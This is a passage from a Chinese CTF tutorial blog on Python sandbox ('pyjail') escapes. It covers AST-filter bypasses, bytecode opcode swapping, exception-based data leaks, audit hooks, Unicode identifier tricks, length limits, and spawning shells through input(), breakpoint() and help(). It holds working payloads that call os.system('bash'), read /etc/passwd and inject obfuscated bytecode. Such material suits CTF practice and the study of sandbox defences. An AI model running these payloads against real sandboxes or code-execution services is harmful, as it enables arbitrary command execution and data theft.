            print("Somewhere else")
        case _:
            print("Not a point")
```

官方的例子，其实x,y都是Point的实例，我们发现这个使用的前提是Point这个类要是可以不断创建新的对象的

那么就可以利用嵌套来不断访问属性打继承链

#### 绕过 ast.Assign 赋值变量

ast.Assign 无法使用时，我们无法直接使用 = 来进行赋值，此时可以使用海象表达式进行绕过。例如：

```
[
    system:=111,
    bash:=222
]
```

此时 AST 树如下,海象表达式用到的是 ast.NamedExpr 而非 ast.Assign

```
Module(
    body=[
        Expr(
            value=List(
                elts=[
                    NamedExpr(
                        target=Name(id='system', ctx=Store()),
                        value=Constant(value=111)),
                    NamedExpr(
                        target=Name(id='bash', ctx=Store()),
                        value=Constant(value=222))],
                ctx=Load()))],
    type_ignores=[])
```

#### 绕过 ast.Constant 获取数字、字符串

题目限制了 ast.Constant，所以无法直接使用数字、字符串常量，但通过其他的函数组合可以构造出数字和字符串。 例如：

```
"" : str()
0  : len([])
"0": str(len([]))
"1": str(len([str()])) 或 str(len([min]))
"2": str(len([str(),str()])) 或 str(len([min,max]))
'A': chr(len([min,min,min,min,min])*len([min,min,min,min,min,min,min,min,min,min,min,min,min]))
```

如果要用数字来构造字符串，通常需要用到 chr 函数，虽然题目的 builtins 没有直接提供 chr 函数，但也可以自己手动实现一个 chr。

当然，题目 builtins 允许 dict 和 list，因此可以直接用这两个函数直接构造出字符串，这种方式在我此前的博客：[pyjail bypass-02 绕过基于字符串匹配的过滤](https://dummykitty.github.io/python/2023/05/30/pyjail-bypass-02-字符串变换绕过.html#list--dict) 中有提到过。

在这个 payload 中，需要构造出 _wrap_close、system、bash

```
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_wrap_close"][0]["system"]("bash")
```

那么就可以通过下面的方式获取到这几个字符串：

```
list(dict(system=[]))[0]            # system
list(dict(_wrap_close=[]))[0]       # _wrap_close
list(dict(bash=[]))[0]              # bash
```

#### 绕过 ast.Subscript 获取列表/字典元素

题目同时限定了 ast.Subscript，因此无法直接使用索引。但 BUILTINS 中给出了 min 函数，该函数可以获取列表中最小的元素，当列表中只有一个元素时，就可以直接取值。

```
min(list(dict(system=[])))            # system
min(list(dict(_wrap_close=[])))       # _wrap_close
min(list(dict(bash=[])))              # bash
```

如果要获取字典元素，可以利用 get 函数来替代 Subscript。例如我需要在 globals 字典中获取 key 为 system 的元素，可以配合 match/case 来获取。

```
match globals:
    case object(get=get_func):
        get_func("system")
```

#### 绕过 ast.For 遍历列表

在构造最终 payload 中，我们还需要在 `__subclasses__()`得到的列表中获取到 _wrap_close 类。

```
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_wrap_close"][0]["system"]("bash")
```

当列表中不只有一个元素且列表中的元素之间无法比较时，正常情况下可以使用 for 来遍历并判断，但 ast.For 被题目过滤了，此时可以使用 filter，如下所示：

```
def filter_func(subclazzes_item):
    [ _wrap_close:=min(list(dict(_wrap_close=[])))]
    match subclazzes_item:
        case object(_＿name_＿=name):
            if name==_wrap_close:
                return subclazzes_item
[
    subclazzes_item:=min(filter(filter_func,subclazzes()))
]
```

fitler 中使用 match/case 和 if 来进行过滤。

除了使用 filter 函数外，还可以使用 `iter` 和 `next` 函数来遍历列表，但题目 BUILTINS 中没有给出这两个函数。

#### 绕过`ast.GeneratorExp`获取生成器栈帧

思路来自于 [[DiceCTF 2024] IRS](https://maplebacon.org/2024/02/dicectf2024-irs/)

payload 如下，且 AST 中不会出现 `ast.GeneratorExp`。

```
def f():
    global x, frame
    frame = x.gi_frame.f_back.f_back
    yield
x = f()
x.send(None)
print(frame)
```

如何理解这段代码：

1. 首先声明了一个生成器 f，
   1. f 内部声明了全局变量 x 和 frame，意味着会在函数外部对其进行操作。
2. x = f() 会实例化一个生成器，但由于生成器的延迟加载，此时生成器不会执行。
3. x.send(None)：这行代码启动了生成器，并让它执行到第一个 yield 语句。

测试代码如下：

```
import ast

flag = "flag{12345}"
code = '''
def f():
    global x, frame
    frame = x.gi_frame.f_back.f_back
    yield
x = f()
x.send(None)
print(frame.f_globals)
'''

print(ast.dump(ast.parse(code, mode='exec'), indent=4))
root = ast.parse(code)
compiled_code = compile(code,"<sandbox>", "exec")
# 又是一段严防死守的过滤
exec(
    compiled_code,
    None,   # globals，也可能是其他值
    None    # locals，也可能是其他值
)
```

### `OPcode`

见过pickle的大概都知道OPcode是个什么东西

> opcode又称为操作码，是将python源代码进行编译之后的结果，python虚拟机无法直接执行human-readable的源代码，因此python编译器第一步先将源代码进行编译，以此得到opcode。例如在执行python程序时一般会先生成一个pyc文件，pyc文件就是编译后的结果，其中含有opcode序列。

那么如何查看一个函数的opcode呢，写个例子看看先

```
import dis

code_str = 'print("a")'
code = compile(code_str, '<string>', 'exec')

dis.dis(code)

print("\nconsts: ", code.co_consts)
print("names: ", code.co_names)
print("code: ", code.co_code.hex())
```

![image-20250704170021243](./images/06.webp)

#### IMPORT_FROM、LOAD_ATTR 相互替换

思路来自于:

- [LA CTF 2023 – Pycjail Project SEKAI](https://sekai.team/blog/lactf-2023/pycjail)
- [TI-1337 Plus CE: Abusing CPython internals kmh’s blog](https://kmh.zone/blog/2021/02/07/ti1337-plus-ce/#another-way-to-leak)

LOAD_ATTR 可以和 IMPORT_FROM 直接替换。

#### LOAD_NAME & LOAD_ATTR

LOAD_ATTR 是用来从对象中获取属性的字节码指令。它通常用于从一个已经加载到栈上的对象（如模块或类实例）中获取某个属性。

例如导入 os.system 函数

```
import os
os.system
```

对应的字节码如下，其中最为关键的就是 LOAD_NAME 和 LOAD_ATTR。

```
  2           0 LOAD_CONST               0 (0)
              2 LOAD_CONST               1 (None)
              4 IMPORT_NAME              0 (os)
              6 STORE_NAME               0 (os)

  3           8 LOAD_NAME                0 (os)
             10 LOAD_ATTR                1 (system)
             12 POP_TOP
             14 LOAD_CONST               1 (None)
             16 RETURN_VALUE

consts:  (0, None)
names:  ('os', 'system')
code:  640064016c005a0065006a01010064015300
6400 -> LOAD_CONST, consts[0] -> 0
6401 -> LOAD_CONST, consts[1] -> None
6c00 -> IMPORT_NAME, names[0] -> os
5a00 -> STORE_NAME, names[0] -> os
6500 -> LOAD_NAME, names[0] -> os
6a01 -> LOAD_ATTR, names[1] -> system
0100 -> POP_TOP
6401 -> LOAD_CONST, consts[1] -> None
5300 -> RETURN_VALUE
```

#### IMPORT_NAME & IMPORT_FROM

如果使用 from 来进行函数导入:

```
from os import sys
```

得到的字节码信息如下，可以看到使用的是 IMPORT_NAME 和 IMPORT_FROM 组合

```
  2           0 LOAD_CONST               0 (0)
              2 LOAD_CONST               1 (('system',))
              4 IMPORT_NAME              0 (os)
              6 IMPORT_FROM              1 (system)
              8 STORE_NAME               1 (system)
             10 POP_TOP
             12 LOAD_CONST               2 (None)
             14 RETURN_VALUE

consts:  (0, ('system',), None)
names:  ('os', 'system')
code:  640064016c006d015a01010064025300
6400 -> LOAD_CONST, consts[0] -> 0
6401 -> LOAD_CONST, consts[1] -> ('system',)
6c00 -> IMPORT_NAME, names[0] -> os
6d01 -> IMPORT_FROM, names[1] -> system
5a01 -> STORE_NAME, arg -> 1
0100 -> POP_TOP
6402 -> LOAD_CONST, consts[2] -> None
5300 -> RETURN_VALUE
```

#### 替换字节码

在 LACTF 2023 Pycjail 这道题的场景中，用户输入的 const、names、code 最终会替换到题目中的一个空函数中并执行。排除掉题目其他的过滤，大致的逻辑如下：

1. 填充 f 函数 co_consts、co_names、co_code
2. 然后执行函数。

测试代码如下：

```
def f():
    pass

f.__code__ = f.__code__.replace(
    co_stacksize=10,
    co_consts=("a", 139, "system", "dir"),
    co_names=tuple("__class__,__base__,__subclasses__,__init__,__globals__".split(",")),
    co_code=bytes.fromhex(trans_bytes("64006a006a01a002a100640119006a036a046402190064038301010064045300")),
)

print("here goes!")
frame = inspect.currentframe()
p = print
r = repr
for k in list(frame.f_globals):
    if k not in ("p", "r", "f"):
        del frame.f_globals[k]

p(r(f()))
```

我们可以使用下面的脚本来生成 payload，我本地的 `_wrap_close` 的索引为 139.

```
import dis
import inspect
from test_opcode_display import display_opcode_py310
code_str = '''
'a'.__class__.__base__.__subclasses__()[139].__init__.__globals__['system']('dir')
'''

code = compile(code_str, '<string>', 'exec')

dis.dis(code)

print("\nconsts: ", code.co_consts)
print("names: ", code.co_names)
print("code: ", code.co_code.hex())

# 64006d006d01a002a100640119006d036d046402190064038301010064045300
```

LOAD_ATTR 对应操作码 6a，IMPORT_FROM 对应字节码为 6d，当我将 6a 直接替换为 6d 时，居然能够正常执行！

也可以用函数来替代

```python
def f():
    return ().__class__.__mro__[1].__subclasses__()[142].__init__.__globals__['system']('cmd')

print(f"code:{f.__code__.co_code}")
print(f"nlocals:{f.__code__.co_nlocals}")
print(f"varnames:{f.__code__.co_varnames}")
print(f"names:{f.__code__.co_names}")
print(f"consts:{f.__code__.co_consts}")
```

这样也能拿到字节码

等效的去替代

```
f.__dict__.update((
        ('c\x6f_c\x6fn\x73t\x73',(0, '', 1, 142, '\x73y\x73tem', 'cmd')),
        ('c\x6f_name\x73', ('__cla\x73\x73__', '__mr\x6f__', '__\x73\x75bcla\x73\x73e\x73__', '__init__', '__gl\x6fbal\x73__')),
        ('c\x6f_c\x6fde',b'\x97\x00\x02\x00d\x01j\x00\x00\x00\x00\x00\x00\x00\x00\x00j\x01\x00\x00\x00\x00\x00\x00\x00\x00d\x02\x19\x00\x00\x00\x00\x00\x00\x00\x00\x00\xa0\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xa6\x00\x00\x00\xab\x00\x00\x00\x00\x00\x00\x00\x00\x00d\x03\x19\x00\x00\x00\x00\x00\x00\x00\x00\x00j\x03\x00\x00\x00\x00\x00\x00\x00\x00j\x04\x00\x00\x00\x00\x00\x00\x00\x00d\x04\x19\x00\x00\x00\x00\x00\x00\x00\x00\x00d\x05\xa6\x01\x00\x00\xab\x01\x00\x00\x00\x00\x00\x00\x00\x00S\x00')
    )),
    f.__setattr__('__c\x6fde__', f.__code__.replace(**f.__dict__)),
    f()
```

### 无回显

在 Python 中使用 exec 函数执行代码时，默认情况下没有输出，如果想要再 exec 中打印结果，就需要在执行代码块时假如 print。

以 `AmateursCTF` 2023 的一道题目为例，题目的源码如下：

```
#!/usr/local/bin/python
from flag import flag

for _ in [flag]:
    while True:
        try:
            code = ascii(input("Give code: "))
            if "flag" in code or "e" in code or "t" in code or "\\" in code:
                raise ValueError("invalid input")
            exec(eval(code))
        except Exception as err:
            print(err)
```

在这道题中，首先通过 ascii 将输入进行转化，使用 ascii 后，即使 unicode，也会被转化为 \u00xx 的形式。然后判断输入中是否出现了 flag、e、t、以及 \。这样的过滤条件基本将 unicode 绕过的方式给限制住了。过滤了 e 和 t， print、help 等输出函数也会被过滤， 而题目使用 exec 来执行 python 代码，因此除了绕过过滤之外，还需要考虑如何获取输出。

注意到这道题添加了一个异常处理，如果 exec 中出现错误，则会将错误信息打印出来，借助异常处理的输出，就可以将 Python 中的一些内部变量给带出来。

#### 利用异常处理

作为客户端输入，结合当前读取变量的场景，python 中可利用的一些异常大多为：

- `KeyError`（键错误）： 当访问字典中不存在的键时引发的错误。（用户输入的键名被应用使用）
- `FileNotFoundError`（文件未找到错误）： 在尝试打开不存在的文件时引发的错误。
- `ValueError`（值错误）： 当函数接收到正确类型的参数，但参数值不合适时引发的错误。

这道题中 _ 与 flag 的值一致，因此我们只需要获取变量 _ 就可以获取 flag。

##### `KeyError`

`KeyError` 出现在访问字典中不存在的键，利用时，可以随便构造一个字典，然后以需要读取的变量作为键名传进去。比如在这道题中输入：

```
Give code: {"1":"2"}[_]
'flag{xxxx}'
```

##### FileNotFoundError

`FileNotFoundError` 出现在找不到指定文件时，将需要读取的变量名传入文件操作函数就可以触发异常。例如 file(python2)、open 等。

但由于题目过滤了 e，这些函数都无法使用，如果需要测试的话可以将过滤的语句删除掉。

```
Give code: open(_)
[Errno 2] No such file or directory: 'flag{xxxx}'
```

##### ValueError

`ValueError` 比较好利用，只需要将需要读取的变量，传入一个函数，该函数的参数类型与这个要读取的变量不一致即可，例如：

```
Give code: int(_)
ValueError: invalid literal for int() with base 10: 'flag{xxxx}'
```

当然这里过滤了 t，int 函数无法使用，可以去寻找一些别的函数。

##### Popen.returncode

在 aliyunCTF 2025 ezoj 这道题中，给出了一个使用 subprocess.Popen 执行 python 脚本，但无回显的情况，

```
        process = subprocess.Popen(
            ["python3", code_filename],
            stdin=infile,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )

        try:
            stdout, stderr = process.communicate(timeout=5)
        except subprocess.TimeoutExpired:
            process.kill()
            raise OJTimeLimitExceed

        if process.returncode != 0:
            raise OJRuntimeError(process.returncode)
```

但是题目给了一个 OJRuntimeError，并且传入了 returncode 属性。returncode 属性用于保存子进程退出时返回的退出码，反映了子进程是在正常结束还是在运行过程中出现异常。

这道题会将错误码发送给客户端：

```
    except OJRuntimeError as e:
        return {"status": "RE", "message": f"Runtime Error: ret={e.args[0]}"}
```

`returncode` 的可能取值有以下几种

- None：表示子进程尚未终止，此时 returncode 还没有被赋值。
- 0：表示子进程成功结束，没有发生错误。
- 正整数：表示子进程执行时出现了错误，返回码通常会反映错误类型或状态码。
- 负整数：（仅在 POSIX 系统中）表示子进程被某个信号强制终止，其数值通常为 -N，其中 N 是引起终止的信号编号。

由于 ascii 也是 0-255，借助这个 returncode 就可以实现回显，但 returncode 仅有一位，所以需要逐位回显。

```
import sys
...

content_len = len(content)
if {loc} < content_len:
    sys.exit(content[{loc}])
else:
    sys.exit(255)
```

### 钩子爹来咯!

钩子是什么?~~钩子就是钩子啊~~

> **Audit Hook**审计钩子是Python3.8开始引入的一项安全功能旨在让 Python 运行时的操作对外部监控工具可见。该功能允许开发者通过注册钩子函数来监控和控制特定的事件，尤其是与安全相关的操作。这种机制为系统管理员、测试人员和安全专家提供了一个有效的手段来检测、记录或阻止特定操作。
>
> 审计钩子通过 `sys.addaudithook()` 函数添加。每当发生特定事件时，Python会调用这些钩子函数，并将事件名称和相关参数传递给它们。钩子函数可以选择记录这些事件，或者在检测到不允许的操作时抛出异常，从而阻止操作继续进行。

而发生审计事件时，Python就会调用这些钩子

Python 中的审计事件包括但不限于以下几类：

- `import`：发生在导入模块时。
- `open`：发生在打开文件时。
- `write`：发生在写入文件时。
- `exec`：发生在执行Python代码时。
- `compile`：发生在编译Python代码时。
- `socket`：发生在创建或使用网络套接字时。
- `os.system`，`os.popen`等：发生在执行操作系统命令时。
- `subprocess.Popen`，`subprocess.run`等：发生在启动子进程时

所有的事件列表可见：

- [Audit events table — Python 3.13.0 documentation](https://docs.python.org/3/library/audit_events.html)
- [PEP 578 – Python Runtime Audit Hooks](https://peps.python.org/pep-0578/)

你可以定义一个函数

```
def waf(event,args):
	if not event in ["builtins.input","builtins.input/result"]:
		raise Exception("Errror")
sys.addaudithook(waf)
```

接着之后的代码一旦不在白名单内就会`raise Exception`

#### 篡改内置函数

### 乱七八糟的WAF

#### 过滤import

**`__import__`**

除了可以使用 import，还可以使用 `__import__`和 `importlib.import_module`来导入模块
`importlib` 需要进行导入后才能够使用

还可以使用`execfile`

```python
__import__('os')
importlib.import_module('os').system('ls')

#py2
execfile('/usr/lib/python2.7/os.py')

#py3
with open('/usr/lib/python3.6/os.py','r') as f:
    exec(f.read())
    #这个是需要事先知道路径的，要用sys.path(if)去事先试探一下
```

**`__loader__`**

`__loader__.load_module`底层实现与 import 不同, 可以绕过audithook

```
__loader__.load_module('os')
```

#### 过滤字母

可以用全角字符绕过半角字符

```
def halfwidth_to_fullwidth(text):
    """将半角字符转换为全角字符"""
    result = []
    for char in text:
        code = ord(char)
        if code == 0x20:  # 半角空格 → 全角空格
            result.append('\u3000')
        elif 0x21 <= code <= 0x7E:  # 可打印ASCII字符 → 全角字符
            result.append(chr(code + 0xFEE0))
        else:  # 其他字符保持不变
            result.append(char)
    return ''.join(result)

# 目标字符串
target_string = "eval"

# 转换并直接打印结果
print(halfwidth_to_fullwidth(target_string))
```

![image-20250703093113593](./images/07.webp)

可以看到绕过成功

还有一种方法也可以绕过，利用特殊的Unicode字符

```
𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗
𝘢𝘣𝘤𝘥𝘦𝘧𝘨𝘩𝘪𝘫𝘬𝘭𝘮𝘯𝘰𝘱𝘲𝘳𝘴𝘵𝘶𝘷𝘸𝘹𝘺𝘻
𝘈𝘉𝘊𝘋𝘌𝘍𝘎𝘏𝘐𝘑𝘒𝘔𝘕𝘖𝘗𝘘𝘙𝘚𝘛𝘜𝘝𝘞𝘟𝘠𝘡
```

```
#coding=utf-8
def convert_to_math_sans_italic(text):
    result = []
    for char in text:
        code = ord(char)
        if 0x30 <= code <= 0x39:
            result.append(chr(code - 0x30 + 0x1D7EC))
        elif 0x61 <= code <= 0x7A:
            result.append(chr(code - 0x61 + 0x1D622))
        elif 0x41 <= code <= 0x5A:
            result.append(chr(code - 0x41 + 0x1D608))
        else:
            result.append(char)
    return ''.join(result)

if __name__ == "__main__":
    original = "eval"
    converted = convert_to_math_sans_italic(original)
    print("原始字符串:", original)
    print("转换结果: ", converted)
```

![image-20250703094342023](./images/08.webp)

可以看到也绕过成功了

但是要注意的是放在语句中时绝对不能用全角字符作开头，会褒姒

![image-20250703094649462](./images/09.webp)

#### 过滤属性

利用一下`getattr`这个函数

功能其实就是获取类的某个属性值

```
>>> getattr(os,'system')('cat /etc/passwd')
root:x:0:0:root:/root:/usr/bin/zsh
```

也可以用`__getattribute__`方法替换

```
>>> os.__getattribute__('system')
<built-in function system>
```

还可以用`__getattr`__

```
这是一个魔术方法
```

#### 行数限制

绕过多行限制的利用手法通常在限制了单行代码的情况下使用,例如 eval, 中间如果存在；或者换行会报错。

```
>>> eval("__import__('os');print(1)")
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
  File "<string>", line 1
    __import__('os');print(1)
```

##### exec

exec 可以支持换行符与`;`

```
>>> eval("exec('__import__(\"os\")\\nprint(1)')")
1
```

##### compile

compile 在 single 模式下也同样可以使用 \n 进行换行, 在 exec 模式下可以直接执行多行代码.

```
eval('''eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec'))''')
```

##### 海象表达式

海象表达式是 Python 3.8 引入的一种新的语法特性，用于在表达式中同时进行赋值和比较操作。

海象表达式的语法形式如下：

```
<expression> := <value> if <condition> else <value>
```

借助海象表达式，我们可以通过列表来替代多行代码：

```
>>> eval('[a:=__import__("os"),b:=a.system("id")]')
uid=1000(kali) gid=0(root) groups=0(root),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),109(netdev),119(wireshark),122(bluetooth),134(scanner),142(kaboxer)
[<module 'os' (frozen)>, 0]
```

#### 长度限制

BYUCTF_2023 中的几道 jail 题对 payload 的长度作了限制

```
eval((__import__("re").sub(r'[a-z0-9]','',input("code > ").lower()))[:130])
```

题目限制不能出现数字字母，构造的目标是调用 open 函数进行读取

```
print(open(bytes([102,108,97,103,46,116,120,116])).read())
```

函数名比较好绕过，直接使用 unicode。数字也可以使用 ord 来获取然后进行相减。我这里选择的是 chr(333).

```
# f = 102 = 333-231 = ord('ō')-ord('ç')
# a = 108 = 333-225 = ord('ō')-ord('á')
# l = 97 = 333-236 = ord('ō')-ord('ì')
# g = 103 = 333-230 = ord('ō')-ord('æ')
# . = 46 = 333-287 = ord('ō')-ord('ğ')
# t = 116 = 333-217 = ord('ō')-ord('Ù')
# x = 120 = = 333-213 = ord('ō')-ord('Õ')

print(open(bytes([ord('ō')-ord('ç'),ord('ō')-ord('á'),ord('ō')-ord('ì'),ord('ō')-ord('æ'),ord('ō')-ord('ğ'),ord('ō')-ord('Ù'),ord('ō')-ord('Õ'),ord('ō')-ord('Ù')])).read())
```

但这样的话其实长度超出了限制。而题目的 eval 表示不支持分号 ;，这种情况下，我们可以添加一个 exec。然后将 ord 以及不变的 `a('ō')` 进行替换。这样就可以构造一个满足条件的 payload

```
exec("a=ord;b=a('ō');print(open(bytes([b-a('ç'),b-a('á'),b-a('ì'),b-a('æ'),b-a('ğ'),b-a('Ù'),b-a('Õ'),b-a('Ù')])).read())")
```

但其实尝试之后发现这个 payload 会报错，原因在于其中的某些 unicode 字符遇到 lower() 时会发生变化，避免 lower 产生干扰，可以在选取 unicode 时选择 ord 值更大的字符。例如 chr(4434)

当然，可以直接使用 input 函数来绕过长度限制。

##### 打开 input 输入

如果沙箱内执行的内容是通过 input 进行传入的话（不是 web 传参），我们其实可以传入一个 input 打开一个新的输入流，然后再输入最终的 payload，这样就可以绕过所有的防护。

以 BYUCTF2023 jail a-z0-9 为例：

```
eval((__import__("re").sub(r'[a-z0-9]','',input("code > ").lower()))[:130])
```

即使限制了字母数字以及长度，我们可以直接传入下面的 payload（注意是 unicode）

```
𝘦𝘷𝘢𝘭(𝘪𝘯𝘱𝘶𝘵())
```

这段 payload 打开 input 输入后，我们再输入最终的 payload 就可以正常执行。

```
__import__('os').system('whoami')
```

打开输入流需要依赖 input 函数，no builtins 的环境中或者题目需要以 http 请求的方式进行输入时，这种方法就无法使用了。

下面是一些打开输入流的方式:

- **sys.stdin.read()**

注意输入完毕之后按 ctrl+d 结束输入

```
>>> eval(sys.stdin.read())
__import__('os').system('whoami')
kali
0
>>>
```

- **sys.stdin.readline()**

```
>>> eval(sys.stdin.readline())
__import__('os').system('whoami')
```

- **sys.stdin.readlines()**

```
>>> eval(sys.stdin.readlines()[0])
__import__('os').system('whoami')
```

在 python2 中，在python 2中，input 函数从标准输入接收输入之后会自动 eval 求值。因此无需在前面加上 eval。但 raw_input 不会自动 eval。

##### breakpoint 函数

pdb 模块定义了一个交互式源代码调试器，用于 Python 程序。它支持在源码行间设置（有条件的）断点和单步执行，检视堆栈帧，列出源码列表，以及在任何堆栈帧的上下文中运行任意 Python 代码。它还支持事后调试，可以在程序控制下调用。

在输入 breakpoint() 后可以代开 Pdb 代码调试器，在其中就可以执行任意 python 代码

```
>>> 𝘣𝘳𝘦𝘢𝘬𝘱𝘰𝘪𝘯𝘵()
--Return--
> <stdin>(1)<module>()->None
(Pdb) __import__('os').system('ls')
a-z0-9.py  exp2.py  exp.py  flag.txt
0
(Pdb) __import__('os').system('sh')
$ ls
a-z0-9.py  exp2.py  exp.py  flag.txt
```

##### help 函数

help 函数可以打开帮助文档. 索引到 os 模块之后可以打开 sh

当我们输入 help 时，注意要进行 unicode 编码，help 函数会打开帮助

```
𝘩𝘦𝘭𝘱()
```

然后输入 os,此时会进入 os 的帮助文档。

```
help> os
```

然后在输入 `!sh` 就可以拿到 /bin/sh, 输入 `!bash` 则可以拿到 /bin/bash

```
help> os
$ ls
a-z0-9.py  exp2.py  exp.py  flag.txt
$
```

## vm逃逸
